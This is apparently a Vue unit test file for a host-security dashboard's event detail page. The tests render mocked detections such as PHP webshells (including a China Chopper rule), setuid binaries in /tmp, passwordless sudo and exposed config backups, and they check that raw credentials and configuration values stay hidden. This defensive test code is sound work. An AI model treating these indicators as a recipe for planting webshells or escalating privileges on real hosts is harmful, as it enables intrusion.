    const wrapper = mount(EventDetailView, { global: { stubs: { RouterLink: RouterLinkStub } } })
    await flushPromises()
    expect(wrapper.text()).toContain('EyouCMS 核心框架面')
    expect(wrapper.text()).toContain('发行文件缺失')
    expect(wrapper.text()).toContain('本次问题集合未截断')
    expect(wrapper.text()).toContain('“没有事件”不能证明核心完整')
    expect(wrapper.text()).not.toContain('/srv/eyou/application/database.php')
    expect(wrapper.text()).not.toContain('RAW_MANIFEST')
  })

  it('renders a location-only WordPress uploads signal without claiming a content match', async () => {
    getEventMock.mockResolvedValue({
      ...sampleEvent(),
      type: 'integrity',
      severity: 'critical',
      score: 92,
      title: 'PHP script in a WordPress media directory',
    })
    getWordPressIntegrityEventEvidenceMock.mockResolvedValue({
      event_id: '42',
      created_at: '2026-08-22T09:00:00.123Z',
      category: 'content',
      rule: 'uploads_php',
      attack_type: 'webshell',
      site_root: '/srv/wp',
      wordpress_version: '6.8.1',
      artifact_path: '/srv/wp/wp-content/uploads/2026/08/shell.php',
      basis: 'location',
    })
    const wrapper = mount(EventDetailView, { global: { stubs: { RouterLink: RouterLinkStub } } })
    await flushPromises()
    expect(getWordPressIntegrityEventEvidenceMock).toHaveBeenCalledWith(
      '42',
      '2026-08-22T09:00:00.123Z',
    )
    expect(wrapper.text()).toContain('WordPress 站点结构证据')
    expect(wrapper.text()).toContain('媒体目录 PHP 脚本')
    expect(wrapper.text()).toContain('/srv/wp/wp-content/uploads/2026/08/shell.php')
    expect(wrapper.text()).toContain('仅位置判定')
    expect(wrapper.text()).toContain('不是内容命中证明')
    expect(wrapper.text()).not.toContain('RAW_PHP_SOURCE')
    expect(wrapper.text()).not.toContain('DB_PASSWORD')
    expect(wrapper.find('.wordpress-integrity-evidence a').exists()).toBe(false)
    expect(wrapper.findAll('button')).toHaveLength(1)
  })

  it('renders a sealed config-backup rule without exposing credential markers or file actions', async () => {
    getEventMock.mockResolvedValue({
      ...sampleEvent(),
      type: 'integrity',
      severity: 'high',
      score: 75,
      title: 'Exposed wp-config.php backup with credentials',
    })
    getWordPressIntegrityEventEvidenceMock.mockResolvedValue({
      event_id: '42',
      created_at: '2026-08-22T09:00:00.123Z',
      category: 'config',
      rule: 'config_backup_exposed',
      attack_type: 'config_exposure',
      site_root: '/srv/wp',
      artifact_path: '/srv/wp/wp-config.php.bak',
    })
    const wrapper = mount(EventDetailView, { global: { stubs: { RouterLink: RouterLinkStub } } })
    await flushPromises()
    expect(wrapper.text()).toContain('含凭据标记的配置备份')
    expect(wrapper.text()).toContain('/srv/wp/wp-config.php.bak')
    expect(wrapper.text()).toContain('凭据标记名称和值')
    expect(wrapper.text()).not.toContain('DB_PASSWORD')
    expect(wrapper.text()).not.toContain('AUTH_KEY')
    expect(wrapper.text()).not.toContain('RAW_CREDENTIAL_VALUE')
    expect(wrapper.find('.wordpress-integrity-evidence a').exists()).toBe(false)
    expect(wrapper.findAll('button')).toHaveLength(1)
  })

  it('renders an EyouCMS static-directory location verdict without inventing content evidence', async () => {
    getEventMock.mockResolvedValue({
      ...sampleEvent(),
      type: 'integrity',
      severity: 'critical',
      score: 92,
      title: 'Executable PHP in static upload directory',
    })
    getEyouCMSIntegrityEventEvidenceMock.mockResolvedValue({
      event_id: '42',
      created_at: '2026-08-22T09:00:00.123Z',
      category: 'content',
      rule: 'ey_uploads_php',
      attack_type: 'webshell',
      site_root: '/srv/eyou',
      eyoucms_version: '1.6.7',
      artifact_path: '/srv/eyou/public/uploads/2026/08/shell.php',
    })
    const wrapper = mount(EventDetailView, { global: { stubs: { RouterLink: RouterLinkStub } } })
    await flushPromises()
    expect(getEyouCMSIntegrityEventEvidenceMock).toHaveBeenCalledWith(
      '42',
      '2026-08-22T09:00:00.123Z',
    )
    expect(wrapper.text()).toContain('EyouCMS 结构边界证据')
    expect(wrapper.text()).toContain('静态目录位置判定')
    expect(wrapper.text()).toContain('/srv/eyou/public/uploads/2026/08/shell.php')
    expect(wrapper.text()).toContain('页面不推断、复述或补写任何文件内容判据')
    expect(wrapper.text()).toContain('不是实时监控，也不是完整站点文件清单')
    expect(wrapper.text()).not.toContain('RAW_PHP_SOURCE')
    expect(wrapper.text()).not.toContain('location+content')
    expect(wrapper.find('.eyoucms-integrity-evidence a').exists()).toBe(false)
    expect(wrapper.findAll('button')).toHaveLength(1)
  })

  it('preserves an EyouCMS app_trace false value while sealing config and credentials', async () => {
    getEventMock.mockResolvedValue({
      ...sampleEvent(),
      type: 'integrity',
      severity: 'medium',
      score: 50,
      title: 'ThinkPHP app_debug enabled on EyouCMS site',
    })
    getEyouCMSIntegrityEventEvidenceMock.mockResolvedValue({
      event_id: '42',
      created_at: '2026-08-22T09:00:00.123Z',
      category: 'config',
      rule: 'ey_debug_enabled',
      attack_type: 'config_exposure',
      site_root: '/srv/eyou',
      artifact_path: '/srv/eyou/application/config.php',
      app_trace_enabled: false,
    })
    const wrapper = mount(EventDetailView, { global: { stubs: { RouterLink: RouterLinkStub } } })
    await flushPromises()
    expect(wrapper.text()).toContain('App Trace：关闭')
    expect(wrapper.text()).toContain('app_trace_enabled=false')
    expect(wrapper.text()).toContain('不公开配置源码或配置项取值文本')
    expect(wrapper.text()).toContain('数据库凭据、口令哈希')
    expect(wrapper.text()).not.toContain('DB_PASSWORD')
    expect(wrapper.text()).not.toContain('RAW_CONFIG_VALUE')
    expect(wrapper.find('.eyoucms-integrity-evidence a').exists()).toBe(false)
    expect(wrapper.findAll('button')).toHaveLength(1)
  })

  it('renders an SSH configuration baseline without inventing directive values', async () => {
    getEventMock.mockResolvedValue({
      ...sampleEvent(),
      type: 'vuln',
      severity: 'high',
      score: 75,
      title: 'SSH permits direct root login',
    })
    getSecurityBaselineEventEvidenceMock.mockResolvedValue({
      event_id: '42',
      created_at: '2026-08-22T09:00:00.123Z',
      category: 'ssh',
      rule: 'sshd_permit_root_login',
      attack_type: 'misconfig',
      service: 'sshd',
      target_path: '/etc/ssh/sshd_config',
    })
    const wrapper = mount(EventDetailView, { global: { stubs: { RouterLink: RouterLinkStub } } })
    await flushPromises()
    expect(getSecurityBaselineEventEvidenceMock).toHaveBeenCalledWith(
      '42',
      '2026-08-22T09:00:00.123Z',
    )
    expect(wrapper.text()).toContain('主机安全基线校准台')
    expect(wrapper.text()).toContain('允许 root 直接登录')
    expect(wrapper.text()).toContain('/etc/ssh/sshd_config')
    expect(wrapper.text()).toContain('配置规则不公开指令名、配置行或实际取值')
    expect(wrapper.text()).toContain('不是 CVE 或版本漏洞结论')
    expect(wrapper.text()).not.toContain('PermitRootLogin yes')
    expect(wrapper.text()).not.toContain('RAW_DIRECTIVE_VALUE')
    expect(wrapper.find('.security-baseline-evidence a').exists()).toBe(false)
    expect(wrapper.findAll('button')).toHaveLength(1)
  })

  it('shows only the fixed Redis weak-password class while keeping requirepass sealed', async () => {
    getEventMock.mockResolvedValue({
      ...sampleEvent(),
      type: 'vuln',
      severity: 'high',
      score: 75,
      title: 'Redis password is a well-known weak value',
    })
    getSecurityBaselineEventEvidenceMock.mockResolvedValue({
      event_id: '42',
      created_at: '2026-08-22T09:00:00.123Z',
      category: 'datastore',
      rule: 'redis_weak_password',
      attack_type: 'misconfig',
      service: 'redis',
      target_path: '/etc/redis/redis.conf',
    })
    const wrapper = mount(EventDetailView, { global: { stubs: { RouterLink: RouterLinkStub } } })
    await flushPromises()
    expect(wrapper.text()).toContain('固定弱口令集合命中')
    expect(wrapper.text()).toContain('Redis requirepass')
    expect(wrapper.text()).toContain('在线弱口令探测')
    expect(wrapper.text()).not.toContain('requirepass hunter2')
    expect(wrapper.text()).not.toContain('RAW_PASSWORD_VALUE')
    expect(wrapper.find('.security-baseline-evidence a').exists()).toBe(false)
  })

  it('preserves the bounded POSIX mode for a permission baseline and offers no action', async () => {
    getEventMock.mockResolvedValue({
      ...sampleEvent(),
      type: 'vuln',
      severity: 'critical',
      score: 92,
      title: 'World-accessible /etc/shadow',
    })
    getSecurityBaselineEventEvidenceMock.mockResolvedValue({
      event_id: '42',
      created_at: '2026-08-22T09:00:00.123Z',
      category: 'perms',
      rule: 'shadow_world_accessible',
      attack_type: 'misconfig',
      service: 'filesystem',
      target_path: '/etc/shadow',
      mode: '0644',
    })
    const wrapper = mount(EventDetailView, { global: { stubs: { RouterLink: RouterLinkStub } } })
    await flushPromises()
    expect(wrapper.text()).toContain('关键路径权限')
    expect(wrapper.text()).toContain('/etc/shadow')
    expect(wrapper.text()).toContain('0644')
    expect(wrapper.text()).toContain('shadow 字节与哈希')
    expect(wrapper.text()).not.toContain('RAW_SHADOW_HASH')
    expect(wrapper.find('.security-baseline-evidence a').exists()).toBe(false)
    expect(wrapper.findAll('button')).toHaveLength(1)
  })

  it('renders the cross-tenant fault line without exposing the resolved symlink destination', async () => {
    getEventMock.mockResolvedValue({
      ...sampleEvent(),
      type: 'vuln',
      severity: 'high',
      score: 80,
      title: 'Cross-site symlink',
    })
    getSiteIsolationEventEvidenceMock.mockResolvedValue({
      event_id: '42',
      created_at: '2026-08-22T09:00:00.123Z',
      category: 'isolation',
      rule: 'cross_site_symlink',
      attack_type: 'cross_site_symlink',
      target_path: '/srv/www/a/public/shared',
      site_domain: 'a.example.com',
      peer_site: 'b.example.com',
    })
    const wrapper = mount(EventDetailView, { global: { stubs: { RouterLink: RouterLinkStub } } })
    await flushPromises()
    expect(getSiteIsolationEventEvidenceMock).toHaveBeenCalledWith('42', '2026-08-22T09:00:00.123Z')
    expect(wrapper.text()).toContain('站点隔离剖面图')
    expect(wrapper.text()).toContain('软链跨入另一站点边界')
    expect(wrapper.text()).toContain('a.example.com')
    expect(wrapper.text()).toContain('b.example.com')
    expect(wrapper.text()).toContain('/srv/www/a/public/shared')
    expect(wrapper.text()).toContain('软链解析目标')
    expect(wrapper.text()).not.toContain('/srv/www/b/private/secret.php')
    expect(wrapper.find('.site-isolation-evidence a').exists()).toBe(false)
    expect(wrapper.findAll('button')).toHaveLength(1)
  })

  it('shows only the bounded shared-user blast radius and no site inventory', async () => {
    getEventMock.mockResolvedValue({
      ...sampleEvent(),
      type: 'vuln',
      severity: 'medium',
      score: 55,
      title: 'No per-site user separation',
    })
    getSiteIsolationEventEvidenceMock.mockResolvedValue({
      event_id: '42',
      created_at: '2026-08-22T09:00:00.123Z',
      category: 'ownership',
      rule: 'no_user_separation',
      attack_type: 'docroot_owner_drift',
      system_user: 'www-data',
      affected_site_count: 3,
    })
    const wrapper = mount(EventDetailView, { global: { stubs: { RouterLink: RouterLinkStub } } })
    await flushPromises()
    expect(wrapper.text()).toContain('多个站点共用系统用户')
    expect(wrapper.text()).toContain('www-data')
    expect(wrapper.text()).toContain('3 sites affected')
    expect(wrapper.text()).toContain('完整站点清单')
    expect(wrapper.text()).not.toContain('a.internal.example')
    expect(wrapper.text()).not.toContain('site_records')
    expect(wrapper.findAll('button')).toHaveLength(1)
  })

  it('renders a suspicious setuid step from fixed mode and path class without file actions', async () => {
    getEventMock.mockResolvedValue({
      ...sampleEvent(),
      type: 'vuln',
      severity: 'critical',
      score: 94,
      title: 'Setuid binary in a suspicious path',
    })
    getPrivilegeSurfaceEventEvidenceMock.mockResolvedValue({
      event_id: '42',
      created_at: '2026-08-22T09:00:00.123Z',
      category: 'suid',
      rule: 'suid_suspicious_path',
      attack_type: 'suid_suspicious_path',
      target_path: '/tmp/rootbash',
      mode: '4755',
      path_class: 'temporary',
    })
    const wrapper = mount(EventDetailView, { global: { stubs: { RouterLink: RouterLinkStub } } })
    await flushPromises()
    expect(getPrivilegeSurfaceEventEvidenceMock).toHaveBeenCalledWith(
      '42',
      '2026-08-22T09:00:00.123Z',
    )
    expect(wrapper.text()).toContain('提权面权限阶梯')
    expect(wrapper.text()).toContain('可疑位置出现 setuid 文件')
    expect(wrapper.text()).toContain('/tmp/rootbash')
    expect(wrapper.text()).toContain('4755')
    expect(wrapper.text()).toContain('全局可写临时目录')
    expect(wrapper.text()).toContain('不证明提权已经发生')
    expect(wrapper.find('.privilege-surface-evidence a').exists()).toBe(false)
    expect(wrapper.findAll('button')).toHaveLength(1)
  })

  it('renders bounded capability identifiers while raw xattr bytes stay sealed', async () => {
    getEventMock.mockResolvedValue({
      ...sampleEvent(),
      type: 'vuln',
      severity: 'high',
      score: 80,
      title: 'File carries privileged capabilities',
    })
    getPrivilegeSurfaceEventEvidenceMock.mockResolvedValue({
      event_id: '42',
      created_at: '2026-08-22T09:00:00.123Z',
      category: 'capability',
      rule: 'cap_dangerous',
      attack_type: 'capability_escalation',
      target_path: '/usr/local/bin/helper',
      mode: '0755',
      capabilities: ['cap_setuid', 'cap_sys_admin'],
    })
    const wrapper = mount(EventDetailView, { global: { stubs: { RouterLink: RouterLinkStub } } })
    await flushPromises()
    expect(wrapper.text()).toContain('Linux 文件能力')
    expect(wrapper.text()).toContain('文件携带高危能力')
    expect(wrapper.text()).toContain('cap_setuid')
    expect(wrapper.text()).toContain('cap_sys_admin')
    expect(wrapper.text()).toContain('原始 security.capability xattr 字节保持封存')
    expect(wrapper.text()).not.toContain('RAW_XATTR_BYTES')
    expect(wrapper.find('.privilege-surface-evidence a').exists()).toBe(false)
  })

  it('renders only synthetic sudo classes and source line without policy subjects or commands', async () => {
    getEventMock.mockResolvedValue({
      ...sampleEvent(),
      type: 'vuln',
      severity: 'high',
      score: 86,
      title: 'Passwordless sudo command-execution primitive',
    })
    getPrivilegeSurfaceEventEvidenceMock.mockResolvedValue({
      event_id: '42',
      created_at: '2026-08-22T09:00:00.123Z',
      category: 'sudo',
      rule: 'sudo_nopasswd_primitive',
      attack_type: 'sudo_privilege_escalation',
      target_path: '/etc/sudoers.d/ops',
      subject_class: 'group',
      command_class: 'interpreter',
      source_line: 17,
    })
    const wrapper = mount(EventDetailView, { global: { stubs: { RouterLink: RouterLinkStub } } })
    await flushPromises()
    expect(wrapper.text()).toContain('免密 sudo 策略')
    expect(wrapper.text()).toContain('用户组主体')
    expect(wrapper.text()).toContain('解释器原语')
    expect(wrapper.text()).toContain('17')
    expect(wrapper.text()).toContain('用户名与别名、命令路径和参数')
    expect(wrapper.text()).not.toContain('alice')
    expect(wrapper.text()).not.toContain('/usr/bin/python')
    expect(wrapper.text()).not.toContain('NOPASSWD: ALL')
    expect(wrapper.find('.privilege-surface-evidence a').exists()).toBe(false)
    expect(wrapper.findAll('button')).toHaveLength(1)
  })

  it('renders a complete package census as a sealed coverage envelope, not a package manager', async () => {
    getEventMock.mockResolvedValue({
      ...sampleEvent(),
      type: 'vuln',
      severity: 'info',
      score: 0,
      title: 'Software package inventory updated',
    })
    getInventorySnapshotEventEvidenceMock.mockResolvedValue({
      event_id: '42',
      created_at: '2026-08-22T09:00:00.123Z',
      kind: 'package',
      ecosystem: 'Ubuntu:24.04:LTS',
      item_count: 842,
      complete: true,
    })
    const wrapper = mount(EventDetailView, { global: { stubs: { RouterLink: RouterLinkStub } } })
    await flushPromises()
    expect(getInventorySnapshotEventEvidenceMock).toHaveBeenCalledWith(
      '42',
      '2026-08-22T09:00:00.123Z',
    )
    expect(wrapper.text()).toContain('清单覆盖封条')
    expect(wrapper.text()).toContain('Ubuntu:24.04:LTS')
    expect(wrapper.text()).toContain('842')
    expect(wrapper.text()).toContain('本轮完整，可参与缺席关闭')
    expect(wrapper.text()).toContain('不证明软件包数据库、站点或组件当前完整、无漏洞或已经修复')
    expect(wrapper.text()).not.toContain('openssl')
    expect(wrapper.text()).not.toContain('3.0.2-1ubuntu1')
    expect(wrapper.find('.inventory-envelope-evidence a').exists()).toBe(false)
    expect(wrapper.findAll('button')).toHaveLength(1)
  })

  it('preserves incomplete CMS semantics while component identities and roots stay sealed', async () => {
    getEventMock.mockResolvedValue({
      ...sampleEvent(),
      type: 'vuln',
      severity: 'info',
      score: 0,
      title: 'CMS version inventory updated',
    })
    getInventorySnapshotEventEvidenceMock.mockResolvedValue({
      event_id: '42',
      created_at: '2026-08-22T09:00:00.123Z',
      kind: 'cms',
      ecosystem: 'SentinelEDR CMS:wordpress-plugin',
      item_count: 18,
      complete: false,
    })
    const wrapper = mount(EventDetailView, { global: { stubs: { RouterLink: RouterLinkStub } } })
    await flushPromises()
    expect(wrapper.text()).toContain('CMS 版本清单')
    expect(wrapper.text()).toContain('SentinelEDR CMS:wordpress-plugin')
    expect(wrapper.text()).toContain('本轮不完整，只保留阳性匹配')
    expect(wrapper.text()).toContain('仍可产生阳性漏洞事实，但不得据此关闭旧事实')
    expect(wrapper.text()).not.toContain('akismet')
    expect(wrapper.text()).not.toContain('/www/wwwroot/customer-a')
    expect(wrapper.find('.inventory-envelope-evidence a').exists()).toBe(false)
    expect(wrapper.findAll('button')).toHaveLength(1)
  })

  it('renders an observed account with expected false without misclassifying it as unexpected', async () => {
    getEventMock.mockResolvedValue({
      ...sampleEvent(),
      type: 'integrity',
      severity: 'info',
      score: 10,
      title: 'CMS privileged database account observed',
    })
    getCMSDBAuditEventEvidenceMock.mockResolvedValue({
      event_id: '42',
      created_at: '2026-08-22T09:00:00.123Z',
      kind: 'account',
      cms: 'eyoucms',
      classification: 'observed',
      attack_type: 'cms_db_account_inventory',
      site_root: '/srv/eyou',
      matches_expected_set: false,
      account: 'ops-admin',
      role: 'role:2',
      enabled: false,
    })
    const wrapper = mount(EventDetailView, { global: { stubs: { RouterLink: RouterLinkStub } } })
    await flushPromises()
    expect(getCMSDBAuditEventEvidenceMock).toHaveBeenCalledWith('42', '2026-08-22T09:00:00.123Z')
    expect(wrapper.text()).toContain('CMS 数据库只读审计')
    expect(wrapper.text()).toContain('只读清册观察')
    expect(wrapper.text()).toContain('EyouCMS 角色 2')
    expect(wrapper.text()).toContain('停用')
    expect(wrapper.text()).toContain('未匹配 / 未配置')
    expect(wrapper.text()).toContain('false 本身不等于异常')
    expect(wrapper.text()).not.toContain('RAW_PASSWORD')
    expect(wrapper.find('.cms-db-audit-evidence a').exists()).toBe(false)
    expect(wrapper.findAll('button')).toHaveLength(1)
  })

  it('renders unexpected plugin metadata without database material or actions', async () => {
    getEventMock.mockResolvedValue({
      ...sampleEvent(),
      type: 'integrity',
      severity: 'medium',
      score: 55,
      title: 'Unexpected active WordPress plugin',
    })
    getCMSDBAuditEventEvidenceMock.mockResolvedValue({
      event_id: '42',
      created_at: '2026-08-22T09:00:00.123Z',
      kind: 'active_plugin',
      cms: 'wordpress',
      classification: 'unexpected',
      attack_type: 'cms_active_plugin_inventory',
      site_root: '/srv/wp',
      matches_expected_set: false,
      plugin: 'rogue/rogue.php',
    })
    const wrapper = mount(EventDetailView, { global: { stubs: { RouterLink: RouterLinkStub } } })
    await flushPromises()
    expect(wrapper.text()).toContain('超出已配置期望集合')
    expect(wrapper.text()).toContain('rogue/rogue.php')
    expect(wrapper.text()).toContain('新出现或发生变化的一项')
    expect(wrapper.text()).toContain('消失项不会产生 removed 事件')
    expect(wrapper.text()).not.toContain('RAW_OPTION_VALUE')
    expect(wrapper.text()).not.toContain('mysql.sock')
    expect(wrapper.find('.cms-db-audit-evidence a').exists()).toBe(false)
    expect(wrapper.findAll('button')).toHaveLength(1)
  })

  describe('M4.509a producer shapes', () => {
    function sshAccepted(method: SSHAuthMethod) {
      getEventMock.mockResolvedValue({
        ...sampleEvent(),
        type: 'ssh',
        severity: 'info',
        score: 10,
        title: 'SSH login accepted',
      })
      getSSHEventEvidenceMock.mockResolvedValue({
        event_id: '42',
        created_at: '2026-08-22T09:00:00.123Z',
        kind: 'accepted_login',
        source_ip: '45.9.148.99',
        method,
        source_port: 55222,
      })
    }

    it('labels keyboard-interactive with a validated submethod instead of a password', async () => {
      sshAccepted('keyboard-interactive/pam')
      const wrapper = mount(EventDetailView, { global: { stubs: { RouterLink: RouterLinkStub } } })
      await flushPromises()
      const section = wrapper.find('.ssh-evidence')
      expect(section.text()).toContain('键盘交互')
      expect(section.find('.ssh-submethod').text()).toBe('子方式 pam')
      expect(section.text()).toContain('质询-应答认证')
      expect(section.text()).toContain('不说明实际凭据类型')
      expect(section.text()).not.toContain('密码')
    })

    it('labels bare keyboard-interactive without inventing a submethod', async () => {
      sshAccepted('keyboard-interactive')
      const wrapper = mount(EventDetailView, { global: { stubs: { RouterLink: RouterLinkStub } } })
      await flushPromises()
      const section = wrapper.find('.ssh-evidence')
      expect(section.text()).toContain('键盘交互')
      expect(section.find('.ssh-submethod').exists()).toBe(false)
      expect(section.text()).toContain('质询-应答认证')
      expect(section.text()).not.toContain('密码')
    })

    it('fails closed on an unrecognized SSH method without echoing or mislabeling it', async () => {
      const methods: SSHAuthMethod[] = [
        'keyboard-interactive/Pam',
        `keyboard-interactive/${'a'.repeat(33)}`,
        'hostbased' as unknown as SSHAuthMethod,
      ]
      for (const method of methods) {
        sshAccepted(method)
        const wrapper = mount(EventDetailView, {
          global: { stubs: { RouterLink: RouterLinkStub } },
        })
        await flushPromises()
        const section = wrapper.find('.ssh-evidence')
        expect(section.text()).toContain('未识别认证方式')
        expect(section.text()).not.toContain('密码')
        expect(section.text()).not.toContain('键盘交互')
        expect(section.text()).not.toContain(method)
        expect(section.find('.ssh-submethod').exists()).toBe(false)
        wrapper.unmount()
      }
    })

    function fimChange(
      title: string,
      operation: 'modified' | 'attributes',
      mode: number,
      severity: 'low' | 'high' = 'high',
    ) {
      getEventMock.mockResolvedValue({ ...sampleEvent(), type: 'fim', severity, score: 75, title })
      const base = {
        event_id: '42',
        created_at: '2026-08-22T09:00:00.123Z',
        kind: 'change' as const,
        file_path: '/usr/local/bin/helper',
        hash: 'b'.repeat(64),
        hash_skipped: false,
        sensitive: false,
        size_bytes: 4096,
        mode,
        uid: 0,
        gid: 0,
        inode: '991',
        mtime_unix: 1775000000,
      }
      getFIMEventEvidenceMock.mockResolvedValue(
        operation === 'modified'
          ? { ...base, operation, previous_hash: 'c'.repeat(64) }
          : { ...base, operation },
      )
    }

    it('renders an attributes-only FIM change as unchanged content with post-change metadata', async () => {
      fimChange('File permissions or ownership changed', 'attributes', 0o640, 'low')
      const wrapper = mount(EventDetailView, { global: { stubs: { RouterLink: RouterLinkStub } } })
      await flushPromises()
      const section = wrapper.find('.fim-evidence')
      expect(section.find('.fim-change-strip').text()).toContain('权限 / 属主变化')
      expect(section.text()).toContain('变化后的权限 / 属主元数据')
      expect(section.text()).toContain('文件内容未变化，仅权限位或属主发生变化')
      expect(section.text()).toContain('变化前的权限与属主不在本证据中')
      expect(section.text()).toContain('0640')
      expect(section.text()).not.toContain('上一基线 SHA-256')
      expect(section.text()).not.toContain('未识别操作')
      expect(section.find('.fim-flag.setid').exists()).toBe(false)
      expect(section.find('.fim-note-row.setid').exists()).toBe(false)
    })

    it('flags a gained setuid/setgid bit only when title, operation and mode agree', async () => {
      const setuid = (1 << 23) | 0o755
      fimChange('File gained setuid/setgid bit', 'attributes', setuid)
      let wrapper = mount(EventDetailView, { global: { stubs: { RouterLink: RouterLinkStub } } })
      await flushPromises()
      expect(wrapper.find('.fim-flag.setid').text()).toBe('获得 setuid / setgid')
      expect(wrapper.find('.fim-note-row.setid').text()).toContain('新获得 setuid / setgid')
      expect(wrapper.find('.fim-note-row.setid').text()).toContain('不代表文件已被执行')
      wrapper.unmount()

      fimChange('File modified and gained setuid/setgid bit', 'modified', (1 << 22) | 0o755)
      wrapper = mount(EventDetailView, { global: { stubs: { RouterLink: RouterLinkStub } } })
      await flushPromises()
      expect(wrapper.find('.fim-change-strip').text()).toContain('内容变更')
      expect(wrapper.find('.fim-flag.setid').exists()).toBe(true)
      expect(wrapper.text()).toContain('上一基线 SHA-256')
      wrapper.unmount()

      const mismatches: Array<[string, 'modified' | 'attributes', number]> = [
        ['File modified and gained setuid/setgid bit', 'attributes', setuid],
        ['File gained setuid/setgid bit', 'modified', setuid],
        ['File gained setuid/setgid bit', 'attributes', 0o755],
        ['File modified', 'modified', setuid],
      ]
      for (const [title, operation, mode] of mismatches) {
        fimChange(title, operation, mode)
        wrapper = mount(EventDetailView, { global: { stubs: { RouterLink: RouterLinkStub } } })
        await flushPromises()
        expect(wrapper.find('.fim-flag.setid').exists()).toBe(false)
        expect(wrapper.find('.fim-note-row.setid').exists()).toBe(false)
        wrapper.unmount()
      }
    })

    it('renders honeypot capacity exhaustion as an operational visibility card, not a tripwire', async () => {
      getEventMock.mockResolvedValue({
        ...sampleEvent(),
        type: 'honeypot',
        severity: 'medium',
        score: 50,
        title: 'Honeypot discovery capacity exceeded',
      })
      getHoneypotEventEvidenceMock.mockResolvedValue({
        event_id: '42',
        created_at: '2026-08-22T09:00:00.123Z',
        kind: 'capacity_exceeded',
        max_entries: 4096,
        max_decoys: 256,
      })
      const wrapper = mount(EventDetailView, { global: { stubs: { RouterLink: RouterLinkStub } } })
      await flushPromises()
      const section = wrapper.find('.honeypot-evidence')
      expect(section.classes()).toContain('capacity_exceeded')
      const card = section.find('.honeypot-capacity')
      expect(card.exists()).toBe(true)
      expect(card.text()).toContain('4,096')
      expect(card.text()).toContain('256')
      expect(card.text()).toContain('诱饵发现预算耗尽')
      expect(card.text()).toContain('蜜罐可见性下降')
      expect(card.text()).toContain('不是攻击结论')
      expect(card.text()).toContain('配置上限而非实际计数')
      expect(section.find('.honeypot-tripwire-strip').exists()).toBe(false)
      expect(section.find('.honeypot-path-row').exists()).toBe(false)
      expect(wrapper.findAll('button')).toHaveLength(1)
    })

    it('explains AST taint rules and the 24-rule catalog without exposing PHP content', async () => {
      getEventMock.mockResolvedValue({
        ...sampleEvent(),
        type: 'webshell',
        severity: 'critical',
        score: 96,
        title: 'PHP webshell detected',
      })
      getWebShellEventEvidenceMock.mockResolvedValue({
        event_id: '42',
        created_at: '2026-08-22T09:00:00.123Z',
        kind: 'signature',
        attack_type: 'php_webshell',
        file_path: '/var/www/html/caidao.php',
        rule_ids: [
          'china_chopper',
          'ast_tainted_eval',
          'ast_tainted_command',
          'ast_tainted_include',
          'ast_user_callable',
        ],
        obfuscated: false,
        decoded_layers: 0,
        scanned_bytes: 1024,
        match_count: 5,
      })
      const wrapper = mount(EventDetailView, { global: { stubs: { RouterLink: RouterLinkStub } } })
      await flushPromises()
      const section = wrapper.find('.webshell-evidence')
      expect(section.text()).toContain('最多 24 个固定规则标识')
      expect(section.findAll('.rule-ledger code')).toHaveLength(5)
      expect(section.findAll('.rule-ledger code.ast')).toHaveLength(4)
      expect(section.find('.rule-ledger code:not(.ast)').text()).toBe('china_chopper')
      const notes = section
        .findAll('.ast-rule-notes li:not(.ast-rule-scope)')
        .map((li) => li.text())
      expect(notes).toEqual([
        'ast_tainted_evalAST 数据流 · 请求参数经数据流进入代码执行（eval 类）',
        'ast_tainted_commandAST 数据流 · 请求参数经数据流进入系统命令执行',
        'ast_tainted_includeAST 数据流 · 请求参数经数据流进入 include / require 文件包含',
        'ast_user_callableAST 数据流 · 请求参数控制动态调用的函数名或回调',
      ])
      expect(section.text()).toContain('PHP 语法树污点分析，仍是静态信号')
      expect(section.text()).not.toContain('<?php')
    })

    it('omits AST notes when only signature rules matched', async () => {
      getEventMock.mockResolvedValue({
        ...sampleEvent(),
        type: 'webshell',
        title: 'PHP webshell detected',
      })
      getWebShellEventEvidenceMock.mockResolvedValue({
        event_id: '42',
        created_at: '2026-08-22T09:00:00.123Z',
        kind: 'signature',
        attack_type: 'php_webshell',
        file_path: '/var/www/html/shell.php',
        rule_ids: ['eval_user_input'],
        obfuscated: false,
        decoded_layers: 0,
        scanned_bytes: 512,
        match_count: 1,
      })
      const wrapper = mount(EventDetailView, { global: { stubs: { RouterLink: RouterLinkStub } } })
      await flushPromises()
      expect(wrapper.find('.rule-ledger code').text()).toBe('eval_user_input')
      expect(wrapper.find('.ast-rule-notes').exists()).toBe(false)
      expect(wrapper.find('.rule-ledger code.ast').exists()).toBe(false)
    })

    it('renders an empty WebLog source as a non-IP placeholder instead of a blank IP', async () => {
      getEventMock.mockResolvedValue({
        ...sampleEvent(),
        type: 'weblog',
        severity: 'high',
        score: 88,
        title: 'Web attack: rce',
      })
      getWebLogEventEvidenceMock.mockResolvedValue({
        event_id: '42',
        created_at: '2026-08-22T09:00:00.123Z',
        attack_type: 'rce',
        matched: ['rce'],
        source_ip: '',
        method: 'POST',
        status: 200,
        response_bytes: 64,
      })
      const wrapper = mount(EventDetailView, { global: { stubs: { RouterLink: RouterLinkStub } } })
      await flushPromises()
      const origin = wrapper.find('.weblog-origin')
      expect(origin.classes()).toContain('non-ip')
      expect(origin.find('code').exists()).toBe(false)
      expect(origin.find('strong').text()).toBe('非 IP 来源')
      expect(origin.text()).toContain('不作为 IP 展示')
      expect(wrapper.text()).toContain('远程命令执行特征')
    })
  })
})
